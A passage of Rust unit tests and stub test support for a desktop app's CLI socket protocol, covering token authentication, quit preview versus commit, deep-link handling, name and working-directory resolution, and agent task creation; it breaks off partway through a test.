        fn apply_diff(&self, _task_id: &str) -> Result<crate::SendDiffResult, crate::SendDiffError> {
            self.apply_result
                .lock()
                .unwrap()
                .take()
                .unwrap_or_else(|| Err(crate::SendDiffError::Other("no scripted apply result".into())))
        }
        fn diff_summary(&self, _task_id: &str) -> Result<crate::TaskDiffSummary, String> {
            self.diff_result
                .lock()
                .unwrap()
                .take()
                .unwrap_or_else(|| Err("no scripted diff result".into()))
        }
        fn find_role_pty(&self, task_id: &str, kind: &str) -> Result<String, String> {
            self.role_ptys
                .lock()
                .unwrap()
                .get(&(task_id.to_string(), kind.to_string()))
                .cloned()
                .ok_or_else(|| match kind {
                    "aux" => "no aux terminal is open in this task".into(),
                    _ => "no agent is running in this task".into(),
                })
        }
        fn find_tab_pty(&self, task_id: &str, tab_id: &str) -> Result<String, String> {
            self.tab_ptys
                .lock()
                .unwrap()
                .get(&(task_id.to_string(), tab_id.to_string()))
                .cloned()
                .ok_or_else(|| "no agent is running in that tab".into())
        }
        fn pty_logs(&self, pty_id: &str, max: usize) -> Result<(Vec<u8>, bool), String> {
            let rings = self.pty_rings.lock().unwrap();
            let (bytes, dropped) =
                rings.get(pty_id).ok_or("the target terminal just closed")?;
            let skip = bytes.len().saturating_sub(max);
            Ok((bytes[skip..].to_vec(), *dropped || skip > 0))
        }
        fn pty_subscribe(&self, pty_id: &str) -> Result<crate::PtyAttachment, String> {
            let rings = self.pty_rings.lock().unwrap();
            let (bytes, _) = rings.get(pty_id).ok_or("the target terminal just closed")?;
            let (tx, rx) = std::sync::mpsc::sync_channel(256);
            self.taps.lock().unwrap().entry(pty_id.to_string()).or_default().push(tx.clone());
            Ok(crate::PtyAttachment {
                pty_id: pty_id.to_string(),
                backlog: bytes.clone(),
                rx,
                tx,
            })
        }
        fn pty_size(&self, pty_id: &str) -> Option<(u16, u16)> {
            self.pty_rings.lock().unwrap().contains_key(pty_id).then_some((24, 80))
        }
        fn pty_pid(&self, pty_id: &str) -> Option<u32> {
            self.pty_pids.lock().unwrap().get(pty_id).copied()
        }
        fn pty_input(&self, pty_id: &str, data: &[u8]) -> Result<(), String> {
            self.pty_inputs.lock().unwrap().push((pty_id.to_string(), data.to_vec()));
            Ok(())
        }
        fn note_remote_interrupt(&self, task_id: &str, pty_id: &str) {
            self.remote_interrupts.lock().unwrap().push((task_id.to_string(), pty_id.to_string()));
        }
        fn note_remote_answer(&self, task_id: &str, pty_id: &str) {
            self.remote_answers.lock().unwrap().push((task_id.to_string(), pty_id.to_string()));
        }
        fn pty_set_size(&self, pty_id: &str, rows: u16, cols: u16, _by: Option<(&str, &str)>) -> Result<(), String> {
            self.resizes.lock().unwrap().push((pty_id.to_string(), rows, cols));
            Ok(())
        }
        fn notify_detach(&self, task_id: &str, reason: &str) {
            self.ops.lock().unwrap().push(format!("detach:{task_id}:{reason}"));
        }
        fn notify_tab_detach(&self, task_id: &str, tab_id: &str, reason: &str) {
            self.ops.lock().unwrap().push(format!("tab_detach:{task_id}:{tab_id}:{reason}"));
        }
        fn stop_tab_ptys(&self, task_id: &str, tab_id: &str) -> u32 {
            self.ops.lock().unwrap().push(format!("stop_tab:{task_id}:{tab_id}"));
            // Removing it models the PTY actually going away, so a second
            // close of the same tab reports killed_pty: false the way
            // the real host would.
            let gone = self
                .tab_ptys
                .lock()
                .unwrap()
                .remove(&(task_id.to_string(), tab_id.to_string()))
                .is_some();
            u32::from(gone)
        }
        fn home_dir(&self) -> Option<PathBuf> {
            self.home.clone()
        }
        fn agent_base_and_dir(&self, t: &Task) -> (String, Option<PathBuf>) {
            self.agent_dirs.get(&t.cli).cloned().unwrap_or_else(|| (t.cli.clone(), None))
        }
    }

    pub(crate) fn req(cmd: Command, token: Option<&str>) -> Request {
        Request { id: "r".into(), token: token.map(str::to_string), profile: None, peer: None, from_task: None, cmd }
    }

    /// Sink that records events; can simulate a hung-up client.
    #[derive(Default)]
    pub(crate) struct VecSink {
        pub(crate) events: Vec<StreamEvent>,
        pub(crate) fail: bool,
    }

    impl EventSink for VecSink {
        fn emit(&mut self, ev: &StreamEvent) -> std::io::Result<()> {
            if self.fail {
                return Err(std::io::Error::new(std::io::ErrorKind::BrokenPipe, "client gone"));
            }
            self.events.push(ev.clone());
            Ok(())
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write as _;
    use test_support::*;

    fn handle(req: &Request, host: &dyn CliHost) -> Reply {
        handle_request(req, host, &mut VecSink::default())
    }

    // ── auth / gating ────────────────────────────────────────────────

    #[test]
    fn hello_needs_no_token_and_reports_protocol() {
        let host = StubHost { enabled: false, ..Default::default() };
        let reply = handle(&req(Command::Hello, None), &host);
        assert!(reply.ok);
        match reply.data {
            Some(ReplyData::Hello(h)) => assert_eq!(h.protocol, proto::PROTOCOL_VERSION),
            other => panic!("expected hello, got {other:?}"),
        }
    }

    // The protocol tolerates unknown fields by design, so a misspelled or
    // renamed flag silently takes serde's default. For this verb that default
    // must be "preview", never "tear the app down".
    #[test]
    fn quit_without_the_commit_field_previews_rather_than_quitting() {
        let host = StubHost { live_agents: (1, 1), ..Default::default() };
        let raw = r#"{"id":"x","token":"tok","cmd":"quit","previw":true}"#;
        let req: Request = serde_json::from_str(raw).expect("unknown fields are tolerated");
        let reply = handle(&req, &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit") };
        assert!(!q.quitting, "a missing commit field must not quit");
        assert_eq!(*host.quit_calls.lock().unwrap(), 0, "typo'd field tore the app down");
    }

    // The cache can name more working tasks than there are tasks with live
    // agents: it is a webview push, and a state inside the 120s staleness
    // window can still lag a PTY that just died. Without the clamp the
    // confirmation reads "kills 1 agent across 1 task. 2 tasks still
    // working", which is nonsense the user is being asked to approve.
    #[test]
    fn quit_clamps_working_tasks_to_tasks_with_live_agents() {
        let host = StubHost { live_agents: (1, 1), ..Default::default() };
        host.push_states(&[
            ("w1", TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true }),
            // Still cached as working, but its agent PTY is already gone.
            ("w3", TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true }),
        ]);
        let reply = handle(&req(Command::Quit { commit: false }, Some("tok")), &host);
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit") };
        assert_eq!(q.tasks_with_agents, 1);
        assert_eq!(q.working_tasks, Some(1), "working must never exceed the task count");
    }

    // `quit` is the most destructive verb on the socket, so the preview /
    // commit split is load-bearing: the CLI asks what would die to build its
    // confirmation question, and that ask must not itself kill anything.
    #[test]
    fn quit_preview_reports_without_tearing_down() {
        let host = StubHost { live_agents: (2, 3), ..Default::default() };
        host.push_states(&[
            ("w1", TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true }),
            ("w3", TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true }),
        ]);
        let reply = handle(&req(Command::Quit { commit: false }, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit, got {reply:?}") };
        assert_eq!((q.tasks_with_agents, q.live_agents), (2, 3));
        assert_eq!(q.working_tasks, Some(1));
        assert!(!q.quitting, "preview must not claim to be quitting");
        assert_eq!(*host.quit_calls.lock().unwrap(), 0, "preview tore the app down");
    }

    #[test]
    fn quit_commits_and_reports_what_died() {
        let host = StubHost { live_agents: (2, 3), ..Default::default() };
        let reply = handle(&req(Command::Quit { commit: true }, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit, got {reply:?}") };
        assert!(q.quitting);
        assert_eq!(q.live_agents, 3);
        // handle_request only ARMS teardown; serve_conn fires it after the
        // reply is written. See quit_replies_before_it_tears_the_app_down.
        assert_eq!(*host.quit_calls.lock().unwrap(), 0);
        assert!(
            QUIT_AFTER_REPLY.with(|f| f.replace(false)),
            "commit did not arm teardown on this thread",
        );
    }

    // GH #192. A `termic://` link that launched a SECOND process hands the
    // URL to the instance that owns the data dir, right before exiting. It
    // must work without a token for the same reason `raise` does: the
    // preflight connection has none, and the URL only pre-fills a dialog a
    // human still has to confirm. If this ever needed auth, a deep link
    // would silently do nothing on Windows/Linux.
    #[test]
    #[cfg(not(windows))]
    fn pasted_image_path_is_escaped_like_a_dragged_file() {
        assert_eq!(paste_path_text("/Users/a/Library/Application Support/x/pasted-1.png"),
            "/Users/a/Library/Application\\ Support/x/pasted-1.png ");
        assert_eq!(paste_path_text("/tmp/it's(1).png"), "/tmp/it\\'s\\(1\\).png ");
    }

    #[test]
    fn clipboard_image_reaches_the_host_and_refuses_bad_input() {
        let host = StubHost::default();
        let tok = Some(host.token());
        // Not base64: refused before the host is asked.
        let bad = handle(&req(Command::ClipboardImage { png: "%%%".into(), task: None }, tok), &host);
        assert_eq!(bad.error.as_ref().map(|e| e.code), Some(ErrorCode::BadRequest));
        // Valid base64 reaches the host's clipboard (the stub has none, so
        // its own error comes back: the routing is what is checked here).
        let ok = handle(&req(Command::ClipboardImage { png: termic_remote::b64(b"png"), task: None }, tok), &host);
        assert_eq!(ok.error.map(|e| e.message), Some("this host has no clipboard".into()));
    }

    #[test]
    fn a_phone_image_for_a_local_task_is_saved_not_put_on_the_clipboard() {
        let mut docker = task("t2", "caged", "p1", "/r/caged");
        docker.docker_sandbox_enabled = true;
        let host = StubHost { projects: vec![project("p1", "repo", "/r")], tasks: vec![task("t1", "plain", "p1", "/r/plain"), docker], ..Default::default() };
        let tok = Some(host.token());
        let send = |t: Option<&str>| handle(&req(Command::ClipboardImage { png: termic_remote::b64(b"png"), task: t.map(Into::into) }, tok), &host).error.map(|e| e.message);
        // A local task goes to the file (the stub cannot save: its error proves the route).
        assert_eq!(send(Some("t1")), Some("this host cannot save images".into()));
        // Docker, an unknown task, or none: the clipboard, as before.
        assert_eq!(send(Some("t2")), Some("this host has no clipboard".into()));
        assert_eq!(send(Some("nope")), Some("this host has no clipboard".into()));
        assert_eq!(send(None), Some("this host has no clipboard".into()));
    }

    #[test]
    fn open_url_is_unauthenticated_and_queues_the_link() {
        let host = StubHost::default();
        let url = "termic://new?project=web&p=hello";
        let reply = handle(&req(Command::OpenUrl { url: url.into() }, None), &host);
        assert!(reply.ok, "open_url was refused: {:?}", reply.error);
        assert_eq!(*host.deep_links.lock().unwrap(), vec![url.to_string()]);
    }

    // The raise rides along with the same verb so the URL and the window
    // coming forward can't land out of order (the alternative, raise-then-
    // open_url as two requests, can interleave with the sender exiting).
    #[test]
    fn open_url_also_raises_the_window() {
        let host = StubHost::default();
        let reply = handle(&req(Command::OpenUrl { url: "termic://new?project=web".into() }, None), &host);
        assert!(reply.ok);
        assert_eq!(*host.raised.lock().unwrap(), 1, "open_url did not raise the window");
    }

    // Rust is a pipe here, not a parser: validation needs the webview's
    // project list, so a nonsense URL still crosses and the webview
    // rejects it with a message naming the problem. Pinning this keeps
    // someone from "helpfully" adding a Rust-side filter that silently
    // swallows links instead.
    #[test]
    fn open_url_does_not_validate_the_url() {
        let host = StubHost::default();
        let junk = "termic://nonsense?whatever";
        let reply = handle(&req(Command::OpenUrl { url: junk.into() }, None), &host);
        assert!(reply.ok);
        assert_eq!(*host.deep_links.lock().unwrap(), vec![junk.to_string()]);
    }

    // Quitting kills every agent, so it sits behind the same gate as the
    // rest: NOT part of the unauthenticated hello/raise surface.
    #[test]
    fn quit_requires_a_token() {
        let host = StubHost::default();
        let reply = handle(&req(Command::Quit { commit: true }, None), &host);
        assert!(!reply.ok);
        assert_eq!(reply.error.as_ref().unwrap().code, ErrorCode::Auth);
        assert_eq!(*host.quit_calls.lock().unwrap(), 0, "unauthenticated quit tore the app down");
    }

    // A stale work-state cache must report 0 working rather than guessing:
    // the question would otherwise overstate what the user is about to lose.
    // The PTY counts are unaffected - they come from the PTY map, not here.
    #[test]
    fn quit_reports_unknown_work_state_when_the_cache_is_stale() {
        let host = StubHost { live_agents: (1, 1), ..Default::default() };
        host.push_states(&[(
            "w1",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        // CACHE_STALE_AFTER is 800ms under cfg(test); let it actually go stale
        // rather than reaching into the cache's internals.
        std::thread::sleep(CACHE_STALE_AFTER + Duration::from_millis(100));
        let reply = handle(&req(Command::Quit { commit: false }, Some("tok")), &host);
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit") };
        assert_eq!(q.working_tasks, None, "a stale cache is UNKNOWN, not zero");
        assert_eq!(q.live_agents, 1, "PTY counts do not depend on the cache");
    }

    #[test]
    fn raise_needs_no_token_and_brings_the_window_to_front() {
        // Raise is unauthenticated (the single-instance handshake) and
        // must work even when the CLI is disabled.
        let host = StubHost { enabled: false, ..Default::default() };
        let reply = handle(&req(Command::Raise, None), &host);
        assert!(reply.ok);
        assert!(reply.data.is_none());
        assert_eq!(*host.raised.lock().unwrap(), 1);
    }

    #[test]
    fn disabled_cli_gets_the_exact_error_before_any_token_check() {
        let host = StubHost { enabled: false, ..Default::default() };
        let reply = handle(&req(Command::List { project: None, quiet: false }, Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::CliDisabled);
        assert_eq!(err.message, proto::CLI_DISABLED_MESSAGE);
    }

    #[test]
    fn bad_or_missing_token_is_refused() {
        let host = StubHost::default();
        for token in [None, Some("wrong")] {
            let reply = handle(&req(Command::List { project: None, quiet: false }, token), &host);
            assert_eq!(reply.error.expect("error").code, ErrorCode::Auth);
        }
    }

    // ── verbs ────────────────────────────────────────────────────────

    #[test]
    fn list_returns_tasks_sorted_and_degrades_without_webview() {
        let host = StubHost::default();
        let reply = handle(&req(Command::List { project: None, quiet: false }, Some("tok")), &host);
        match reply.data {
            Some(ReplyData::List(l)) => {
                let names: Vec<String> =
                    l.tasks.iter().map(|t| format!("{}/{}", t.project, t.name)).collect();
                assert_eq!(names, ["api/fix-auth", "web/fix-auth", "web/solo"]);
                assert!(l.tasks.iter().all(|t| t.work_state.is_none()));
            }
            other => panic!("expected list, got {other:?}"),
        }
    }

    #[test]
    fn list_filters_by_project_and_rejects_unknown() {
        let host = StubHost::default();
        let reply = handle(
            &req(Command::List { project: Some("api".into()), quiet: false }, Some("tok")),
            &host,
        );
        match reply.data {
            Some(ReplyData::List(l)) => {
                assert_eq!(l.tasks.len(), 1);
                assert_eq!(l.tasks[0].project, "api");
            }
            other => panic!("expected list, got {other:?}"),
        }
        let reply = handle(
            &req(Command::List { project: Some("nope".into()), quiet: false }, Some("tok")),
            &host,
        );
        assert_eq!(reply.error.expect("error").code, ErrorCode::NotFound);
    }

    #[test]
    fn list_carries_webview_work_state_when_available() {
        let mut states = HashMap::new();
        states.insert("w3".to_string(), WorkStateInfo { state: "working".into(), tabs: 2, hydrated: true });
        let host = StubHost { states: Some(states), ..Default::default() };
        let reply = handle(&req(Command::List { project: None, quiet: false }, Some("tok")), &host);
        let Some(ReplyData::List(l)) = reply.data else { panic!() };
        let solo = l.tasks.iter().find(|t| t.name == "solo").unwrap();
        assert_eq!(solo.work_state.as_deref(), Some("working"));
        assert_eq!(solo.open_tabs, Some(2));
        // Tasks the webview did not report stay unknown, not "idle".
        let other = l.tasks.iter().find(|t| t.project == "api").unwrap();
        assert!(other.work_state.is_none());
    }

    #[test]
    fn two_windows_merge_and_the_window_running_a_task_wins() {
        let st = |s: &str| TaskAgentState { usage: None, props: Default::default(), state: s.into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true };
        let cache = AgentCache::new();
        // The Work window runs t1; the Personal window knows t1 too but
        // runs nothing for it, and has its own t2.
        cache.update_from("work", HashMap::from([("t1".to_string(), st("idle"))]));
        cache.update_from("personal", HashMap::from([("t1".to_string(), st("inactive")), ("t2".to_string(), st("working"))]));
        let snap = cache.snapshot();
        assert_eq!(snap.states["t1"].state, "idle", "the running window's view, whichever pushed last");
        assert_eq!(snap.states["t2"].state, "working");
        // And again in the other order: no flipping.
        cache.update_from("work", HashMap::from([("t1".to_string(), st("idle"))]));
        assert_eq!(cache.snapshot().states["t1"].state, "idle");
        assert_eq!(cache.snapshot().states["t2"].state, "working", "the other window's tasks stay");
    }

    #[test]
    fn agent_cache_updates_bump_seq_and_wake_waiters() {
        let cache = AgentCache::new();
        assert!(cache.snapshot().age.is_none(), "no push yet");
        let mut states = HashMap::new();
        states.insert(
            "w1".to_string(),
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 2, queued: 1, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        );
        cache.update(states);
        let snap = cache.snapshot();
        assert!(snap.age.is_some());
        assert_eq!(snap.states["w1"].state, "working");
        // A waiter behind the current seq returns immediately.
        assert_eq!(cache.wait_change(0, Duration::from_millis(1)), 1);
        // A waiter at the current seq times out without a push.
        assert_eq!(cache.wait_change(1, Duration::from_millis(5)), 1);
    }

    #[test]
    fn status_resolves_and_reports_depth_fields() {
        let host = StubHost::default();
        let reply = handle(
            &req(Command::Status { task: Some("solo".into()), project: None, cwd: None }, Some("tok")),
            &host,
        );
        match reply.data {
            Some(ReplyData::Status(s)) => {
                assert_eq!(s.task.summary.name, "solo");
                assert_eq!(s.task.sandbox, "off");
                assert_eq!(s.task.sessions, 0);
                assert!(s.task.dirty_files.is_none());
            }
            other => panic!("expected status, got {other:?}"),
        }
    }

    #[test]
    fn open_by_name_selects_and_raises() {
        let host = StubHost::default();
        let reply = handle(
            &req(
                Command::Open { task: Some("solo".into()), project: None, tab: None, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Open(o)) = reply.data else { panic!() };
        assert!(o.raised);
        assert_eq!(o.task.unwrap().id, "w3");
        assert_eq!(*host.opened.lock().unwrap(), vec!["w3".to_string()]);
    }

    #[test]
    fn open_without_match_still_raises() {
        let host = StubHost::default();
        let reply = handle(
            &req(
                Command::Open { task: None, project: None, tab: None, cwd: Some("/elsewhere".into()) },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Open(o)) = reply.data else { panic!() };
        assert!(o.raised);
        assert!(o.task.is_none());
        assert!(host.opened.lock().unwrap().is_empty());
    }

    #[test]
    fn open_on_a_tab_asks_the_window_and_stays_put_when_there_is_none() {
        let go = |host: &StubHost, task: Option<&str>| handle(
            &req(Command::Open { task: task.map(Into::into), project: None, tab: Some("2".into()), cwd: Some("/elsewhere".into()) }, Some("tok")),
            host,
        );
        let host = StubHost::default();
        host.script_rpc("open_task", Ok(serde_json::Value::Null));
        assert!(go(&host, Some("solo")).ok);
        assert_eq!(*host.raised.lock().unwrap(), 1);

        for (sent, code) in [("cli_open_tab:unknown_tab: No tab \"2\"", ErrorCode::NotFound), ("cli_open_tab:ambiguous_tab: twice", ErrorCode::Ambiguous)] {
            let host = StubHost::default();
            host.script_rpc("open_task", Err(sent.into()));
            let e = go(&host, Some("solo")).error.unwrap();
            assert_eq!(e.code, code);
            assert!(!e.message.contains("cli_open_tab"), "{}", e.message);
            assert_eq!(*host.raised.lock().unwrap(), 0, "the window must stay as it was");
        }
        // No task resolved: a tab of nothing.
        let host = StubHost::default();
        assert_eq!(go(&host, None).error.unwrap().code, ErrorCode::NotFound);
        assert_eq!(*host.raised.lock().unwrap(), 0);
    }

    // ── name resolution ──────────────────────────────────────────────

    #[test]
    fn ambiguous_name_lists_candidates() {
        let host = StubHost::default();
        let err = resolve_by_name(&host.projects, &host.tasks, "fix-auth", None).unwrap_err();
        assert_eq!(err.code, ErrorCode::Ambiguous);
        assert!(err.message.contains("api/fix-auth"));
        assert!(err.message.contains("web/fix-auth"));
    }

    #[test]
    fn project_flag_and_qualified_name_disambiguate() {
        let host = StubHost::default();
        let t = resolve_by_name(&host.projects, &host.tasks, "fix-auth", Some("api")).unwrap();
        assert_eq!(t.id, "w2");
        let t = resolve_by_name(&host.projects, &host.tasks, "web/fix-auth", None).unwrap();
        assert_eq!(t.id, "w1");
    }

    #[test]
    fn id_matches_and_archived_tasks_are_invisible() {
        let mut host = StubHost::default();
        let t = resolve_by_name(&host.projects, &host.tasks, "w2", None).unwrap();
        assert_eq!(t.name, "fix-auth");
        host.tasks[2].archived = true;
        let err = resolve_by_name(&host.projects, &host.tasks, "solo", None).unwrap_err();
        assert_eq!(err.code, ErrorCode::NotFound);
    }

    // ── cwd resolution ───────────────────────────────────────────────

    #[test]
    fn cwd_resolves_worktree_by_longest_prefix() {
        let host = StubHost::default();
        let t = resolve_by_cwd(&host.projects, &host.tasks, "/tasks/web/solo/src/deep")
            .unwrap()
            .unwrap();
        assert_eq!(t.id, "w3");
        // Sibling dir with a shared prefix but no path-segment boundary.
        assert!(resolve_by_cwd(&host.projects, &host.tasks, "/tasks/web/solo2")
            .unwrap()
            .is_none());
    }

    #[test]
    fn cwd_prefers_worktree_over_main_checkout() {
        let mut host = StubHost::default();
        // A main-checkout task at a path that is ALSO an ancestor of a
        // worktree task path: worktree wins (worktree-first rule).
        let mut main = task("m1", "root", "p1", "/tasks/web");
        main.is_main_checkout = true;
        host.tasks.push(main);
        let t = resolve_by_cwd(&host.projects, &host.tasks, "/tasks/web/solo").unwrap().unwrap();
        assert_eq!(t.id, "w3");
        let t = resolve_by_cwd(&host.projects, &host.tasks, "/tasks/web").unwrap().unwrap();
        assert_eq!(t.id, "m1");
    }

    #[test]
    fn cwd_resolves_composition_members() {
        let mut host = StubHost::default();
        host.tasks[2].composition = vec![crate::TaskMember {
            path: "/members/api-wt".into(),
            ..Default::default()
        }];
        let t = resolve_by_cwd(&host.projects, &host.tasks, "/members/api-wt/src")
            .unwrap()
            .unwrap();
        assert_eq!(t.id, "w3");
    }

    #[test]
    fn shared_main_checkout_is_ambiguous() {
        let mut host = StubHost::default();
        for (id, name) in [("m1", "root-a"), ("m2", "root-b")] {
            let mut t = task(id, name, "p1", "/repo/web");
            t.is_main_checkout = true;
            host.tasks.push(t);
        }
        let err = resolve_by_cwd(&host.projects, &host.tasks, "/repo/web/src").unwrap_err();
        assert_eq!(err.code, ErrorCode::Ambiguous);
        assert!(err.message.contains("web/root-a"));
        assert!(err.message.contains("web/root-b"));
    }

    // ── new ──────────────────────────────────────────────────────────

    fn new_cmd(name: &str, project: Option<&str>) -> Command {
        Command::New {
            name_from_branch: false,
            name: name.into(),
            prompt: None,
            prompt_ref: None,
            agent: None,
            agent_args: Vec::new(),
            mode: None,
            base: None,
            checkout: None,
            from: None,
            resume: None,
            sandbox: None,
            yolo: false,
            account: None,
            project: project.map(str::to_string),
            open: false,
            wait: false,
            timeout_ms: None,
            cwd: None,
            parent_task: None,
            parent_tab: None,
            pr: None,
            members: Vec::new(),
        }
    }

    /// The creation log the desktop shows (one line per event, no newline)
    /// streams ahead of the setup script, a line each, for a phone or the CLI.
    #[test]
    fn new_streams_the_creation_log_before_setup_output() {
        let mut host = StubHost::default();
        host.create_lines = vec!["Creating worktree".into(), "Copying .env".into()];
        host.setup_chunks = vec!["npm install\n".into()];
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut sink = VecSink::default();
        let reply = handle_request(&req(new_cmd("shiny", Some("web")), Some("tok")), &host, &mut sink);
        assert!(reply.ok, "{reply:?}");
        let data: Vec<&str> = sink.events.iter().filter(|e| e.event == "setup_output").filter_map(|e| e.data.as_deref()).collect();
        assert_eq!(data, ["Creating worktree\n", "Copying .env\n", "npm install\n"]);
    }

    #[test]
    fn new_creates_streams_setup_and_replies_at_spawn() {
        let mut host = StubHost::default();
        host.setup_chunks = vec!["npm install\n".into(), "done\n".into()];
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut sink = VecSink::default();
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent_args, .. } = &mut cmd {
            *agent_args = vec!["--effort".into(), "low".into(), "--model".into(), "worker".into()];
        }
        let reply = handle_request(&req(cmd, Some("tok")), &host, &mut sink);
        let Some(ReplyData::New(n)) = reply.data else { panic!("expected new, got {reply:?}") };
        assert_eq!(n.task.id, "nw1");
        assert_eq!(n.task.name, "shiny");
        assert_eq!(n.task.project, "web");
        assert!(n.wait.is_none(), "no --wait means reply at spawn");
        let kinds: Vec<&str> = sink.events.iter().map(|e| e.event.as_str()).collect();
        assert_eq!(kinds, ["setup_output", "setup_output", "created"]);
        assert_eq!(sink.events[0].data.as_deref(), Some("npm install\n"));
        assert_eq!(sink.events[2].task.as_ref().unwrap().id, "nw1");
        // The webview got the resolved project and the raw inputs.
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls.len(), 1);
        assert_eq!(calls[0].0, "new_task");
        assert_eq!(calls[0].1["projectId"], "p1");
        assert_eq!(calls[0].1["name"], "shiny");
        assert_eq!(
            calls[0].1["agentArgs"],
            serde_json::json!(["--effort", "low", "--model", "worker"]),
        );
        assert!(calls[0].1["promptId"].is_null(), "no prompt, no prompt id");
    }

    #[test]
    fn new_passes_a_known_parent_task_and_drops_an_unknown_one() {
        // A live caller task groups the new one under it and forwards parentTabId.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { parent_task, parent_tab, .. } = &mut cmd {
            *parent_task = Some("w2".into());
            *parent_tab = Some("tab-parent".into());
        }
        assert!(handle(&req(cmd, Some("tok")), &host).ok);
        {
            let calls = host.rpc_calls.lock().unwrap();
            assert_eq!(calls[0].1["parentTaskId"], "w2");
            assert_eq!(calls[0].1["parentTabId"], "tab-parent");
        }

        // A stale id (another data dir, a guess) is not an error: the create
        // goes through ungrouped and drops parentTabId.
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { parent_task, parent_tab, .. } = &mut cmd {
            *parent_task = Some("no-such-task".into());
            *parent_tab = Some("tab-parent".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        assert!(calls[0].1["parentTaskId"].is_null());
        assert!(calls[0].1["parentTabId"].is_null());
    }

    #[test]
    fn new_resolves_project_from_cwd_worktree_first() {
        let host = StubHost::default();
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1" })));
        let mut cmd = new_cmd("shiny", None);
        if let Command::New { cwd, .. } = &mut cmd {
            // Inside w2's worktree, which belongs to project api even
            // though no project root contains this path.
            *cwd = Some("/tasks/api/fix-auth/src".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1["projectId"], "p2");
    }

    #[test]
    fn new_in_unregistered_repo_names_the_root() {
        let mut host = StubHost::default();
        host.git_root = Some("/repo/elsewhere".into());
        let mut cmd = new_cmd("shiny", None);
        if let Command::New { cwd, .. } = &mut cmd {
            *cwd = Some("/repo/elsewhere/sub".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::UnregisteredProject);
        assert_eq!(err.data.unwrap()["root"], "/repo/elsewhere");
        // Nowhere at all: plain not-found pointing at --project.
        let mut host = StubHost::default();
        host.git_root = None;
        let mut cmd = new_cmd("shiny", None);
        if let Command::New { cwd, .. } = &mut cmd {
            *cwd = Some("/nowhere".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("error");
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("--project"), "{}", err.message);
    }

    #[test]
    fn new_same_name_is_a_clean_conflict_not_cleanup() {
        let host = StubHost::default();
        let reply = handle(&req(new_cmd("fix-auth", Some("web")), Some("tok")), &host);
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::Conflict);
        assert!(err.message.contains("web/fix-auth"), "{}", err.message);
        // Nothing reached the webview: the create never started.
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn new_validates_mode_sandbox_and_agent() {
        let host = StubHost::default();
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { mode, .. } = &mut cmd {
            *mode = Some("detached".into());
        }
        assert_eq!(handle(&req(cmd, Some("tok")), &host).error.unwrap().code, ErrorCode::BadRequest);
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { sandbox, .. } = &mut cmd {
            *sandbox = Some("jail".into());
        }
        assert_eq!(handle(&req(cmd, Some("tok")), &host).error.unwrap().code, ErrorCode::BadRequest);
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent, .. } = &mut cmd {
            *agent = Some("gpt-9".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("claude"), "lists available agents: {}", err.message);
        // --wait with a work-done-incapable agent is refused upfront.
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { agent, wait, .. } = &mut cmd {
            *agent = Some("nodone".into());
            *wait = true;
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
    }

    #[test]
    fn new_accepts_a_qualified_project_name() {
        // `new api/shiny` from anywhere = project api, task shiny,
        // mirroring the read verbs' qualified form.
        let host = StubHost::default();
